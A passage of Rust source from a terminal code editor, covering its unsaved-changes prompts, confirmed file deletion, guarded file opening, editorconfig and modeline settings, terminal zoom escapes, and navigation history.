                self.status = t!("status.paste_cancelled").into();
            }
            _ => {}
        }
    }

    // ----- unsaved-changes prompt (close tab / quit) ---------------------

    /// Display name of the active buffer, for the unsaved-changes prompt.
    fn active_tab_name(&self) -> String {
        self.editor
            .active_tab()
            .and_then(|t| t.path.as_ref())
            .and_then(|p| p.file_name().map(|s| s.to_string_lossy().into_owned()))
            .unwrap_or_else(|| t!("ui.untitled").to_string())
    }

    /// Index of the first tab with unsaved changes the open walk has not yet
    /// answered (skipping read-only images).
    fn first_dirty_tab(&self) -> Option<usize> {
        self.editor
            .tabs
            .iter()
            .enumerate()
            .find(|(i, t)| t.dirty && !t.is_image() && !self.unsaved_discarded.contains(i))
            .map(|(i, _)| i)
    }

    /// Close the active tab, prompting first if it has unsaved changes.
    fn request_close_active(&mut self) {
        self.forget_unsaved_walk();
        if self
            .editor
            .active_tab()
            .is_some_and(|t| t.dirty && !t.is_image())
        {
            self.unsaved = Some(UnsavedPrompt {
                mode: UnsavedMode::CloseTab,
                name: self.active_tab_name(),
            });
        } else {
            self.do_close_active();
        }
    }

    /// Close the active tab unconditionally.
    fn do_close_active(&mut self) {
        if let Some(p) = self.editor.close_active() {
            self.lsp_close(&p);
            self.push_closed_tab(p);
        }
        self.status = t!("status.closed_buffer").into();
    }

    /// Drop what an earlier, abandoned walk was leading to.
    fn forget_unsaved_walk(&mut self) {
        self.after_unsaved = None;
        self.unsaved_discarded.clear();
    }

    /// Quit, prompting for each tab that has unsaved changes first.
    fn request_quit(&mut self) {
        self.forget_unsaved_walk();
        if let Some(idx) = self.first_dirty_tab() {
            self.editor.active = idx;
            self.unsaved = Some(UnsavedPrompt {
                mode: UnsavedMode::Quit,
                name: self.active_tab_name(),
            });
        } else {
            self.flags.insert(AppFlags::SHOULD_QUIT);
        }
    }

    /// Do `then`, which closes every tab, after asking about each dirty one
    /// as quitting does. Cancel leaves the tabs and the workspace as they are.
    fn ask_unsaved_before(&mut self, then: AfterUnsaved) {
        self.forget_unsaved_walk();
        if let Some(idx) = self.first_dirty_tab() {
            self.editor.active = idx;
            self.after_unsaved = Some(then);
            self.unsaved = Some(UnsavedPrompt {
                mode: UnsavedMode::Quit,
                name: self.active_tab_name(),
            });
        } else {
            self.finish_unsaved_walk(Some(then));
        }
    }

    /// Every dirty tab is answered: drop the discarded text for good, then
    /// quit, or do what the walk was for.
    fn finish_unsaved_walk(&mut self, then: Option<AfterUnsaved>) {
        let active = self.editor.active;
        for i in std::mem::take(&mut self.unsaved_discarded) {
            self.editor.active = i;
            self.drop_active_backup(None);
            if let Some(t) = self.editor.active_tab_mut() {
                t.dirty = false;
            }
        }
        self.editor.active = active;
        match then {
            None => {
                self.flags.insert(AppFlags::SHOULD_QUIT);
            }
            Some(AfterUnsaved::CloseAll) => {
                for p in self.editor.close_all() {
                    self.push_closed_tab(p);
                }
                self.focus = Focus::Editor;
                self.status = t!("status.closed_all").into();
            }
            Some(AfterUnsaved::SwitchWorkspace(path)) => self.switch_workspace(&path, &[]),
            Some(AfterUnsaved::OpenWorkspace(path)) => self.workspace_open(&path),
            Some(AfterUnsaved::EnterRemote(connected)) => self.enter_remote(*connected),
        }
    }

    /// After a dirty tab is resolved during the walk, move on to the next one
    /// (or, when none remain, quit or do what the walk was for).
    fn advance_quit(&mut self) {
        if let Some(idx) = self.first_dirty_tab() {
            self.editor.active = idx;
            let name = self.active_tab_name();
            if let Some(u) = self.unsaved.as_mut() {
                u.name = name;
            }
        } else {
            self.unsaved = None;
            let then = self.after_unsaved.take();
            self.finish_unsaved_walk(then);
        }
    }

    /// Handle a key in the unsaved-changes prompt: `s` saves, `d` discards, `c`/Esc keeps the
    /// buffer open.
    fn unsaved_key(&mut self, key: KeyEvent) {
        // With no question open there is nothing to answer: `s` must not
        // start a save (or a Save As prompt) behind the user's back.
        if self.unsaved.is_none() {
            return;
        }
        match key.code {
            KeyCode::Char('s' | 'S') => self.unsaved_save(),
            KeyCode::Char('d' | 'D') => self.unsaved_discard(),
            KeyCode::Char('c' | 'C') | KeyCode::Esc => {
                self.unsaved = None;
                self.forget_unsaved_walk();
            }
            _ => {}
        }
    }

    /// Save the active buffer, then continue the close/quit it was guarding. If
    /// the buffer is untitled, [`save`](Self::save) opens a Save As prompt and the
    /// chain stops there (the user can re-trigger close/quit afterward).
    fn unsaved_save(&mut self) {
        let mode = self.unsaved.as_ref().map(|u| u.mode);
        self.save();
        // Untitled buffers route to Save As (still dirty here) or a save failed;
        // either way, drop the prompt and let that flow take over.
        if self.editor.active_tab().is_some_and(|t| t.dirty) {
            self.unsaved = None;
            self.forget_unsaved_walk();
            return;
        }
        match mode {
            Some(UnsavedMode::CloseTab) => {
                self.unsaved = None;
                self.do_close_active();
            }
            Some(UnsavedMode::Quit) => self.advance_quit(),
            None => self.unsaved = None,
        }
    }

    /// Discard unsaved changes and continue the close/quit being guarded.
    fn unsaved_discard(&mut self) {
        // Discarding is a decision: no backup should offer the text back.
        if self.unsaved.is_some() {
            self.drop_active_backup(None);
        }
        match self.unsaved.as_ref().map(|u| u.mode) {
            Some(UnsavedMode::CloseTab) => {
                self.unsaved = None;
                self.do_close_active();
            }
            Some(UnsavedMode::Quit) => {
                self.unsaved_discarded.push(self.editor.active);
                self.advance_quit();
            }
            None => self.unsaved = None,
        }
    }

    // ----- explorer delete (with confirm) --------------------------------

    /// Whether Delete should move to the OS trash rather than remove
    /// outright (T209): the `explorer_delete` setting, defaulting to the
    /// safer trash behavior for any value other than the literal `"hard"`
    /// (including an old config file that predates this setting, or a typo).
    fn explorer_delete_uses_trash(&self) -> bool {
        self.settings.explorer_delete != "hard"
    }

    /// Ask for confirmation before deleting the explorer selection; the wording depends on
    /// whether the delete goes to the OS trash or is permanent.
    fn explorer_delete_request(&mut self) {
        let paths = self.explorer.selected_paths();
        if paths.is_empty() {
            return;
        }
        let key = if self.explorer_delete_uses_trash() {
            "confirm.delete"
        } else {
            "confirm.delete_hard"
        };
        self.confirm = Some(Confirm {
            message: t!(key, n = paths.len()).to_string(),
            paths,
            kind: ConfirmKind::Delete,
        });
    }

    /// Handle a key for the generic yes/no confirmation. Feature-specific confirmations
    /// (remote, Jupyter, hot exit, open large/binary file, Save As overwrite, destructive Git
    /// operations) are routed to their own handlers first; the rest are the explorer delete
    /// confirmation.
    fn confirm_key(&mut self, key: KeyEvent) {
        if self.remote_confirm_key(key)
            || self.http_confirm_key(key)
            || self.fhir_confirm_key(key)
            || self.jupyter_confirm_key(key)
            || self.hot_exit_confirm_key(key)
            || self.crash_confirm_key(key)
        {
            return;
        }
        if let Some(kind) = self.confirm.as_ref().map(|c| c.kind).filter(|k| {
            matches!(
                k,
                ConfirmKind::OpenLarge | ConfirmKind::OpenBinary | ConfirmKind::OpenLargeViewer
            )
        }) {
            let take_path =
                |app: &mut Self| app.confirm.take().and_then(|c| c.paths.into_iter().next());
            match key.code {
                KeyCode::Char('y' | 'Y') => {
                    if let Some(path) = take_path(self) {
                        match kind {
                            ConfirmKind::OpenLarge => self.open_path_with(&path, false, true),
                            ConfirmKind::OpenLargeViewer => self.open_large_file_viewer(&path),
                            _ => self.open_binary_file(&path),
                        }
                    }
                }
                // A large file can open read-only in the viewer instead (T733).
                KeyCode::Char('v' | 'V') if kind == ConfirmKind::OpenLarge => {
                    if let Some(path) = take_path(self) {
                        self.open_large_file_viewer(&path);
                    }
                }
                KeyCode::Char('n' | 'N') | KeyCode::Esc => {
                    self.confirm = None;
                    self.status = t!("status.open_cancelled").into();
                }
                _ => {}
            }
            return;
        }
        if let Some(target) = self.save_as_overwrite.clone() {
            if self
                .confirm
                .as_ref()
                .is_some_and(|c| c.paths.as_slice() == std::slice::from_ref(&target))
            {
                match key.code {
                    KeyCode::Char('y' | 'Y') => {
                        self.confirm = None;
                        self.save_as_overwrite = None;
                        self.save_active_as_now(target);
                    }
                    KeyCode::Char('n' | 'N') | KeyCode::Esc => {
                        self.confirm = None;
                        self.save_as_overwrite = None;
                        self.status = t!("status.save_as_cancelled").into();
                    }
                    _ => {}
                }
                return;
            }
            // A different confirm replaced it: forget the stale target.
            self.save_as_overwrite = None;
        }
        if let Some(kind) = self.confirm.as_ref().map(|c| c.kind).filter(|k| {
            matches!(
                k,
                ConfirmKind::GitDiscard
                    | ConfirmKind::StageAllAndCommit
                    | ConfirmKind::GitStashDrop
                    | ConfirmKind::GitWorktreeRemove
                    | ConfirmKind::GitReviewDiscard
                    | ConfirmKind::GitReviewDiscardAll
                    | ConfirmKind::GitReviewDiscardLines
            )
        }) {
            self.git_confirm_key(kind, key);
            return;
        }
        if let Some(kind) = self.confirm.as_ref().map(|c| c.kind).filter(|k| {
            matches!(
                k,
                ConfirmKind::CoworkShareTerminal | ConfirmKind::CoworkTerminalInput
            )
        }) {
            self.cowork_confirm_key(kind, key);
            return;
        }
        match key.code {
            KeyCode::Char('y' | 'Y') => {
                if let Some(c) = self.confirm.take() {
                    self.delete_confirmed(&c.paths);
                }
            }
            KeyCode::Char('n' | 'N') | KeyCode::Esc => {
                self.confirm = None;
                self.status = t!("status.delete_cancelled").into();
            }
            _ => {}
        }
    }

    /// Delete (or trash) the confirmed explorer paths, closing their buffers.
    fn delete_confirmed(&mut self, paths: &[PathBuf]) {
        // T623: servers may want to clean up references first (`willDeleteFiles`).
        let items: Vec<FileOpItem> = paths.iter().map(|p| lsp_file_ops::item(p)).collect();
        if self.ask_servers_before(&[(FileOp::Delete, items)]) {
            self.hold_file_op(lsp_file_ops::FileOpCont::Delete(paths.to_vec()));
            return;
        }
        self.delete_confirmed_now(paths);
    }

    /// Delete (or trash) the explorer paths now, then tell language servers.
    fn delete_confirmed_now(&mut self, paths: &[PathBuf]) {
        let use_trash = self.explorer_delete_uses_trash();
        let mut removed = 0;
        let auth = crate::authority::current();
        let mut gone = Vec::new();
        for path in paths {
            // Canonicalize before removing so buffer paths still match.
            let canon = auth.canonicalize(path).unwrap_or_else(|_| path.clone());
            let item = lsp_file_ops::item(path);
            let result = if use_trash {
                auth.trash(path)
            } else {
                auth.remove_path(path)
            };
            match result {
                Ok(()) => {
                    self.close_buffers_under(&canon);
                    gone.push(item);
                    removed = removed.plus(1);
                }
                Err(e) => self
                    .messages
                    .error(t!("msg.delete_failed", path = path.display(), error = e).to_string()),
            }
        }
        if !gone.is_empty() {
            self.announce_file_ops(&[(FileOp::Delete, gone)]);
        }
        self.explorer.clear_marks();
        self.explorer.rebuild();
        self.status = t!("status.deleted_n", n = removed).to_string();
    }

    /// Move open buffers when their file (or containing directory) is moved.
    fn relocate_buffers(&mut self, src: &Path, dest: &Path) {
        for tab in &mut self.editor.tabs {
            let Some(p) = tab.path.clone() else { continue };
            if p == src {
                tab.path = Some(dest.to_path_buf());
            } else if let Ok(rel) = p.strip_prefix(src) {
                tab.path = Some(dest.join(rel));
            }
        }
    }

    /// Close buffers whose file (or containing directory) was deleted.
    fn close_buffers_under(&mut self, path: &Path) {
        let mut i = 0;
        while i < self.editor.tabs.len() {
            let under = self
                .editor
                .tabs
                .get(i)
                .and_then(|t| t.path.as_ref())
                .is_some_and(|p| p == path || p.starts_with(path));
            if under {
                self.editor.tabs.remove(i);
            } else {
                i = i.plus(1);
            }
        }
        if self.editor.tabs.is_empty() {
            self.editor.new_tab();
        } else if self.editor.active >= self.editor.tabs.len() {
            self.editor.active = self.editor.tabs.len().minus(1);
        }
    }

    /// Enter on the explorer selection: toggle a directory, or open a file in the editor
    /// (recorded as a jump) and focus the editor.
    fn open_or_expand_selected(&mut self) {
        if let Some(node) = self.explorer.selected_node() {
            if node.is_dir {
                self.explorer.toggle_selected();
            } else {
                let path = node.path.clone();
                self.with_jump(|s| {
                    s.open_path(&path, false);
                    s.focus = Focus::Editor;
                });
            }
        }
    }

    /// Arrow-scan preview: opening the highlighted file in an ephemeral tab.
    fn preview_selected(&mut self) {
        if !self.settings.misc.preview_tabs {
            return;
        }
        if let Some(node) = self.explorer.selected_node()
            && !node.is_dir
            && !is_image_path(&node.path)
            && !is_pdf_path(&node.path)
        {
            let path = node.path.clone();
            if let Err(e) = self.editor.open(&path, true) {
                self.messages.push(
                    crate::messages::Level::Warn,
                    t!("msg.preview_open_failed", error = e).to_string(),
                );
            }
        }
    }

    /// Handle a key in the messages dock: Up/Down move, `x`/Delete/Enter dismiss the selected
    /// message, Esc returns focus to the editor.
    fn messages_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => self.messages.up(),
            KeyCode::Down => self.messages.down(),
            KeyCode::Char('x') | KeyCode::Delete | KeyCode::Enter => self.messages.close_selected(),
            KeyCode::Esc => self.focus = Focus::Editor,
            _ => {}
        }
    }

    /// Handle a key in the bottom dock (command output): arrows, paging and Home/End scroll,
    /// Esc returns focus to the editor.
    fn bottomdock_key(&mut self, key: KeyEvent) {
        // A page is the dock's visible height (minus its top border).
        let page = usize::from(self.layout.bottom_dock.height.minus(1)).max(1);
        match key.code {
            KeyCode::Up => self.bottom_dock.scroll_up(1),
            KeyCode::Down => self.bottom_dock.scroll_down(1, page),
            KeyCode::PageUp => self.bottom_dock.scroll_up(page),
            KeyCode::PageDown => self.bottom_dock.scroll_down(page, page),
            KeyCode::Home => self.bottom_dock.scroll_to_top(),
            KeyCode::End => self.bottom_dock.scroll_to_bottom(),
            KeyCode::Esc => self.focus = Focus::Editor,
            _ => {}
        }
    }

    /// Open `path` in a tab; with `preview` it uses the ephemeral preview tab. The size and
    /// binary checks live in `open_path_with`, which this calls without bypassing them.
    fn open_path(&mut self, path: &Path, preview: bool) {
        self.open_path_with(path, preview, false);
    }

    /// [`App::open_path`] for a caller that then moves the cursor: whether
    /// the focused tab is now `path`. `false` when the file is gone, was
    /// refused, or is only asking first or shown in the Large File Viewer, so
    /// the cursor of the file still focused is left alone (T965).
    fn open_target(&mut self, path: &Path) -> bool {
        self.open_path(path, false);
        let target = Self::canonical_target(path);
        self.editor
            .active_tab()
            .and_then(|t| t.path.as_deref())
            .is_some_and(|p| p == path || Self::canonical_target(p) == target)
    }

    /// The size above which opening a file asks first: `large_file_mb` megabytes
    /// (T571), never more than the warning threshold (T830, 500 MiB), so a
    /// file past that always asks with a memory warning, even when
    /// `large_file_mb` is `0`.
    fn max_text_bytes(settings: &Settings, thresholds: crate::large_file::Thresholds) -> u64 {
        thresholds
            .load_limit(Self::ask_bytes(settings))
            .min(crate::fileops::HARD_MAX_TEXT_BYTES)
    }

    /// The user's `large_file_mb` limit in bytes; `0` for none.
    fn ask_bytes(settings: &Settings) -> u64 {
        settings.editor_behavior.large_file_mb.times(1024 * 1024)
    }

    /// Replace the warning and viewer thresholds (T830), for tests that
    /// cannot write a 500 MB file.
    #[cfg(test)]
    pub(crate) fn set_open_thresholds(&mut self, thresholds: crate::large_file::Thresholds) {
        self.open_thresholds = thresholds;
        self.editor.max_text_bytes = Self::max_text_bytes(&self.settings, thresholds);
    }

    /// [`App::open_path`]; `past_size_limit` is set once the user confirmed
    /// opening a file larger than `large_file_mb`.
    fn open_path_with(&mut self, path: &Path, preview: bool, past_size_limit: bool) {
        if is_image_path(path) {
            if !preview {
                self.open_image(path);
                self.record_recent(path);
            }
            return;
        }
        if is_pdf_path(path) {
            if !preview {
                self.open_pdf(path);
                self.record_recent(path);
            }
            return;
        }
        // Which files were open before, so a file counts as newly opened even
        // when it takes over the empty starting tab (tab count unchanged).
        let open_before: Vec<PathBuf> = self
            .editor
            .tabs
            .iter()
            .filter_map(|t| t.path.clone())
            .collect();
        let opened = if past_size_limit {
            self.editor.open_unbounded(path, preview)
        } else {
            self.editor.open(path, preview)
        };
        match opened {
            Ok(()) => {
                let opened_new = self
                    .active_path()
                    .is_some_and(|p| !open_before.contains(&p));
                if !preview {
                    self.editor.promote_active();
                    self.record_recent(path);
                    // Restore the persisted undo tree for a freshly opened file.
                    if opened_new && self.settings.editor_behavior.persistent_undo {
                        self.restore_persistent_undo(path);
                    }
                    // Offer back unsaved text a crash left behind (T629).
                    if opened_new && let Some(p) = self.active_path() {
                        self.check_backup_on_open(&p);
                    }
                }
                self.apply_editorconfig_indent(path);
                self.status = if self
                    .editor
                    .active_tab()
                    .is_some_and(|t| t.editor.syntax_off_for_size())
                {
                    // Too large for Tree-sitter (T830): say why it is plain.
                    t!(
                        "status.opened_syntax_off",
                        path = self.root_relative(path),
                        mb = crate::editor_core::code::SYNTAX_MAX_BYTES >> 20
                    )
                    .to_string()
                } else {
                    t!("status.opened", path = self.root_relative(path)).to_string()
                };
                // A built-in language server would start for it: ask first
                // (not for a preview, such as arrowing through the explorer).
                if !preview {
                    self.maybe_prompt_lsp_trust(path);
                    // Trusted already: look up its language's server now.
                    self.add_builtin_lsp_server_for(path);
                    // An `.ipynb` opens as a notebook (T804).
                    self.notebook_after_open(path);
                }
            }
            Err(e) => self.report_open_failure(path, preview, &e),
        }
    }

    /// Reload every clean buffer whose file changed on disk (after a branch
    /// switch, an external edit, an agenda write), through the same guard an
    /// open uses (T656). A file the guard refuses — now a FIFO or device, past
    /// the size limit, or binary — keeps its buffer and is reported as a
    /// warning, instead of stalling the UI thread on the read. Returns how many
    /// buffers were reloaded.
    pub(super) fn reload_clean_buffers(&mut self) -> usize {
        use crate::fileops::TextReadError;
        let outcome = self.editor.reload_clean_from_disk_checked();
        for (path, why) in outcome.refused {
            let reason = match why {
                TextReadError::NotRegular => t!("msg.open_not_regular"),
                TextReadError::TooLarge => t!("msg.open_too_large"),
                TextReadError::Binary => t!("msg.open_binary"),
            };
            self.messages.warn(
                t!(
                    "msg.reload_refused_path",
                    path = path.display(),
                    error = reason
                )
                .to_string(),
            );
        }
        outcome.reloaded
    }

    /// Say why `path` did not open. A file over the size limit, or a binary one,
    /// asks whether to open it anyway (or in the byte editor) instead of failing,
    /// unless this was only an arrow-key preview (T571).
    fn report_open_failure(&mut self, path: &Path, preview: bool, e: &std::io::Error) {
        use crate::fileops::TextReadError;
        // Over a lost connection, don't try another round trip for the size.
        let lost = self.note_remote_error(e);
        let why = TextReadError::from_io(e);
        let size = if lost {
            0
        } else {
            crate::authority::current()
                .metadata(path)
                .map_or(0, |m| m.len)
        };
        let plan = self
            .open_thresholds
            .plan(size, Self::ask_bytes(&self.settings));
        let to_viewer = plan == crate::large_file::OpenPlan::Viewer;
        // The Large File Viewer reads local files only (T733).
        let viewer = !lost && crate::authority::current().is_local();
        let mb = size.div_ceil(1024 * 1024);
        // Past the viewer threshold no buffer is offered: the file opens
        // read-only in the Large File Viewer straight away (T830).
        if !preview && to_viewer && viewer && matches!(why, Some(TextReadError::TooLarge)) {
            self.open_large_file_viewer(path);
            if self.large_file.is_some() {
                self.messages.info(
                    t!(
                        "msg.large_file_degraded",
                        path = self.root_relative(path),
                        mb = mb
                    )
                    .to_string(),
                );
            }
            return;
        }
        if !preview && !to_viewer {
            let ask = match why {
                Some(TextReadError::TooLarge) => {
                    let mut message = t!(
                        "confirm.open_large",
                        path = self.root_relative(path),
                        mb = mb
                    )
                    .to_string();
                    if plan == crate::large_file::OpenPlan::Warn {
                        message.push(' ');
                        message.push_str(&t!("confirm.open_large_warning"));
                    }
                    if viewer {
                        message.push(' ');
                        message.push_str(&t!("confirm.open_large_view_hint"));
                    }
                    Some((ConfirmKind::OpenLarge, message))
                }
                Some(TextReadError::Binary) => Some((
                    ConfirmKind::OpenBinary,
                    t!("confirm.open_binary", path = path.display()).to_string(),
                )),
                _ => None,
            };
            if let Some((kind, message)) = ask {
                self.confirm = Some(Confirm {
                    message,
                    paths: vec![path.to_path_buf()],
                    kind,
                });
                return;
            }
        }
        let reason = match why {
            Some(TextReadError::NotRegular) => t!("msg.open_not_regular").to_string(),
            Some(TextReadError::TooLarge) => t!("msg.open_too_large").to_string(),
            Some(TextReadError::Binary) => t!("msg.open_binary").to_string(),
            None => e.to_string(),
        };
        if preview {
            self.status = t!(
                "msg.open_failed_path",
                path = path.display(),
                error = reason
            )
            .to_string();
            return;
        }
        self.messages.error(
            t!(
                "msg.open_failed_path",
                path = path.display(),
                error = reason
            )
            .to_string(),
        );
    }

    /// Open a binary file in the byte editor, saving straight back to the file
    /// (not through a text buffer, which would corrupt non-UTF-8 bytes) (T571).
    fn open_binary_file(&mut self, path: &Path) {
        // At most one byte past the ceiling, so a huge file can't exhaust memory.
        let read =
            crate::authority::current().read_limited(path, crate::fileops::HARD_MAX_TEXT_BYTES + 1);
        match read {
            Ok(bytes)
                if u64::try_from(bytes.len())
                    .is_ok_and(|n| n <= crate::fileops::HARD_MAX_TEXT_BYTES) =>
            {
                self.edit
                    .open_edit_bytes(crate::edit_bytes::Hex::from_bytes(bytes));
                self.edit_bytes_file = Some(path.to_path_buf());
            }
            Ok(_) => self.messages.error(
                t!(
                    "msg.open_failed_path",
                    path = path.display(),
                    error = t!("msg.open_too_large")
                )
                .to_string(),
            ),
            Err(e) => self
                .messages
                .error(t!("msg.open_failed_path", path = path.display(), error = e).to_string()),
        }
    }

    /// Restore the active buffer's persisted undo tree, if one was saved for this
    /// file and its content still matches.
    fn restore_persistent_undo(&mut self, path: &Path) {
        let Some(tab) = self.editor.active_tab() else {
            return;
        };
        // The text is copied only when a saved history exists (T749).
        if let Some(history) = crate::undo_store::load_with(path, || tab.text())
            && let Some(tab) = self.editor.active_tab_mut()
        {
            tab.editor.code_mut().set_history(history);
        }
    }

    /// Apply the active tab's per-buffer settings: its language's overrides
    /// (T627) for indent and display, then the `.editorconfig` indent
    /// (style/size) for `path`, when `EditorConfig` support is enabled and
    /// the file's config specifies one.
    fn apply_editorconfig_indent(&mut self, path: &Path) {
        let settings = self.buffer_settings();
        let auto_pair = settings.typing.auto_pair;
        let rainbow = settings.editor_visual.rainbow_brackets;
        let relative = settings.gutter.relative_line_numbers;
        // Only a language override touches indent and display: otherwise the
        // tab keeps what the editor gave it (and any View toggle since).
        let language = matches!(settings, std::borrow::Cow::Owned(_)).then(|| {
            (
                settings.indent_string(),
                settings.gutter.line_numbers,
                settings.gutter.show_whitespace,
                settings.editor_visual.soft_wrap,
            )
        });
        let prose_wrap = settings.prose.prose_soft_wrap;
        drop(settings);
        let modeline = self.active_modeline();
        let ec_indent = self
            .settings
            .typing
            .editorconfig
            .then(|| crate::editorconfig::resolve(path).indent_string())
            .flatten();
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        tab.editor.set_auto_pair(auto_pair);
        tab.editor.set_rainbow_brackets(rainbow);
        tab.editor.set_relative_line_numbers(relative);
        if let Some((indent, numbers, whitespace, wrap)) = language {
            tab.editor.set_indent(Some(indent));
            tab.editor.show_line_numbers(numbers);
            tab.editor.show_whitespace(whitespace);
            tab.editor.set_soft_wrap(wrap);
        } else if prose_wrap && matches!(tab.editor.code_ref().lang(), "markdown" | "org") {
            // Prose reads better wrapped than scrolled sideways.
            tab.editor.set_soft_wrap(true);
        }
        if let Some(indent) = ec_indent {
            tab.editor.set_indent(Some(indent));
        }
        // The file's own modelines win over its .editorconfig.
        if let Some(indent) = modeline.indent_string() {
            tab.editor.set_indent(Some(indent));
        }
        if let Some(wrap) = modeline.soft_wrap {
            tab.editor.set_soft_wrap(wrap);
        }
    }

    /// The active buffer's Vim modelines and Emacs file variables
    /// (`modeline_lines`, `crates/vix-editorconfig/spec`), read from its first
    /// and last lines only, so a large buffer costs no more than a small one.
    fn active_modeline(&self) -> crate::editorconfig::modeline::Modeline {
        use crate::editorconfig::modeline;
        let lines = self.settings.typing.modeline_lines;
        let Some(tab) = self.editor.active_tab().filter(|_| lines > 0) else {
            return modeline::Modeline::default();
        };
        let code = tab.editor.code_ref();
        let n = code.len_lines();
        // Two head lines at least: an Emacs `-*-` line may follow a `#!` line.
        let head: String = (0..n.min(lines.max(2)))
            .map(|i| code.line(i).to_string())
            .collect();
        let tail: String = (n.minus(modeline::TAIL_LINES.max(lines))..n)
            .map(|i| code.line(i).to_string())
            .collect();
        modeline::parse(&head, &tail, lines)
    }

    /// Ring the terminal bell (`\x07`) — the one signal a state change can
    /// reliably send outside the visible screen (T557,
    /// `docs/accessibility/index.md`): audible on terminals with a sound
    /// bell, or flashed on ones configured for a visual bell instead,
    /// either way perceivable by someone not looking at the screen when it
    /// happens. Callers gate this behind `Settings::accessibility.
    /// bell_on_command_done` (or a future sibling setting) — this helper
    /// itself has no opinion on when ringing it is appropriate.
    fn ring_bell() {
        use std::io::Write;
        let mut out = std::io::stdout();
        let _ = out.write_all(b"\x07");
        let _ = out.flush();
    }

    /// Escape sequence for terminal font zoom, by `$TERM` and direction
    /// (`+1` larger, `-1` smaller, `0` reset).
    fn zoom_sequence(term: &str, delta: i32) -> Option<&'static [u8]> {
        if term.contains("rxvt") {
            match delta {
                d if d > 0 => Some(b"\x1b]720;1\x07"),
                d if d < 0 => Some(b"\x1b]721;1\x07"),
                _ => None, // urxvt has no reset sequence
            }
        } else if term.contains("xterm") {
            match delta {
                d if d > 0 => Some(b"\x1b]50;#+1\x07"),
                d if d < 0 => Some(b"\x1b]50;#-1\x07"),
                _ => Some(b"\x1b]50;#0\x07"),
            }
        } else {
            None
        }
    }

    /// Best-effort terminal font zoom. A TUI cannot portably resize the font, so
    /// this emits the escape sequence for terminals that support one (xterm
    /// `OSC 50`, urxvt `OSC 720/721`) based on `$TERM`; on other terminals it
    /// reports that font size is controlled by the terminal itself. `delta`: +1
    /// larger, -1 smaller, 0 reset.
    fn terminal_zoom(&mut self, delta: i32) {
        let term = std::env::var("TERM").unwrap_or_default();
        self.terminal_zoom_for(&term, delta);
    }

    /// Testable core of [`Self::terminal_zoom`] for an explicit `$TERM` value.
    fn terminal_zoom_for(&mut self, term: &str, delta: i32) {
        use std::io::Write;
        if let Some(bytes) = Self::zoom_sequence(term, delta) {
            let mut out = std::io::stdout();
            let _ = out.write_all(bytes);
            let _ = out.flush();
            self.status = t!("status.zoom_sent").to_string();
        } else {
            self.status = t!("status.zoom_unsupported").to_string();
        }
    }

    /// Toggle bracket/quote auto-pairing for every open buffer and persist it.
    fn toggle_auto_pair(&mut self) {
        self.settings.typing.auto_pair = !self.settings.typing.auto_pair;
        let on = self.settings.typing.auto_pair;
        for tab in &mut self.editor.tabs {
            tab.editor.set_auto_pair(on);
        }
        self.status = t!(if on {
            "status.auto_pair_on"
        } else {
            "status.auto_pair_off"
        })
        .to_string();
    }

    /// Toggle rainbow (depth-colored) brackets for every open buffer and persist it.
    fn toggle_rainbow_brackets(&mut self) {
        self.settings.editor_visual.rainbow_brackets =
            !self.settings.editor_visual.rainbow_brackets;
        let on = self.settings.editor_visual.rainbow_brackets;
        for tab in &mut self.editor.tabs {
            tab.editor.set_rainbow_brackets(on);
        }
        self.status = t!("status.rainbow_brackets", on = on).to_string();
    }

    /// Push a just-closed file path onto the reopen stack (most-recent last),
    /// de-duplicated and capped.
    fn push_closed_tab(&mut self, path: PathBuf) {
        self.closed_tabs.retain(|p| p != &path);
        self.closed_tabs.push(path);
        let cap = 20;
        if self.closed_tabs.len() > cap {
            let drop = self.closed_tabs.len().minus(cap);
            self.closed_tabs.drain(0..drop);
        }
    }

    /// Reopen the most recently closed tab whose file still exists.
    fn reopen_closed_tab(&mut self) {
        while let Some(path) = self.closed_tabs.pop() {
            if crate::authority::current().is_file(&path) {
                self.with_jump(|s| {
                    s.open_path(&path, false);
                    s.focus = Focus::Editor;
                });
                return;
            }
        }
        self.status = t!("status.no_closed_tab").to_string();
    }

    /// Record a real (non-preview) file open at the front of the recent list,
    /// de-duplicated and capped. Stored canonicalized so reopening is reliable.
    fn record_recent(&mut self, path: &Path) {
        let canon = crate::authority::current()
            .canonicalize(path)
            .unwrap_or_else(|_| path.to_path_buf());
        let entry = canon.to_string_lossy().into_owned();
        let max = self.settings.recent_files_max;
        let recent = &mut self.settings.recent_files;
        recent.retain(|p| p != &entry);
        recent.insert(0, entry);
        recent.truncate(max);
    }

    // ----- position history (Alt+Left / Alt+Right) -----------------------

    /// The active file's cursor as a navigation-history/bookmark location, or `None` for a
    /// buffer without a path.
    fn current_location(&self) -> Option<Location> {
        let tab = self.editor.active_tab()?;
        let path = tab.path.clone()?;
        let (line, col) = tab.cursor_1based();
        Some(Location { path, line, col })
    }

    /// Run a cursor-moving jump `f`, recording the origin and destination in the
    /// position history so Alt+Left/Right can revisit them.
    fn with_jump<F: FnOnce(&mut Self)>(&mut self, f: F) {
        let origin = self.current_location();
        f(self);
        let dest = self.current_location();
        // Drop any forward history, then append origin then destination.
        if !self.nav_history.is_empty() {
            self.nav_history.truncate(self.nav_idx.plus(1));
        }
        if let Some(o) = origin
            && self.nav_history.last() != Some(&o)
        {
            self.nav_history.push(o);
        }
        if let Some(d) = dest
            && self.nav_history.last() != Some(&d)
        {
            self.nav_history.push(d);
        }
        // Keep the newest `NAV_HISTORY_CAP` entries, like Vim's jumplist (T830).
        if let Some(excess) = self.nav_history.len().checked_sub(NAV_HISTORY_CAP) {
            self.nav_history.drain(..excess);
        }
        self.nav_idx = self.nav_history.len().minus(1);
    }

    /// Go to the previous entry in the position history (Alt+Left).
    fn nav_back(&mut self) {
        if self.nav_history.is_empty() || self.nav_idx == 0 {
            self.status = t!("status.no_earlier").into();
            return;
        }
        self.nav_idx = self.nav_idx.minus(1);
        let Some(loc) = self.nav_history.get(self.nav_idx).cloned() else {
            return;
        };
        self.navigate_to(&loc);
    }

    /// Go to the next entry in the position history (Alt+Right).
    fn nav_forward(&mut self) {
        if self.nav_idx.plus(1) >= self.nav_history.len() {
            self.status = t!("status.no_later").into();
            return;
        }
        self.nav_idx = self.nav_idx.plus(1);
        let Some(loc) = self.nav_history.get(self.nav_idx).cloned() else {
            return;
        };
        self.navigate_to(&loc);
    }

    /// Go to a recorded location without itself recording a new jump.
    fn navigate_to(&mut self, loc: &Location) {
        if !self.open_target(&loc.path) {
            return;
        }
        self.editor
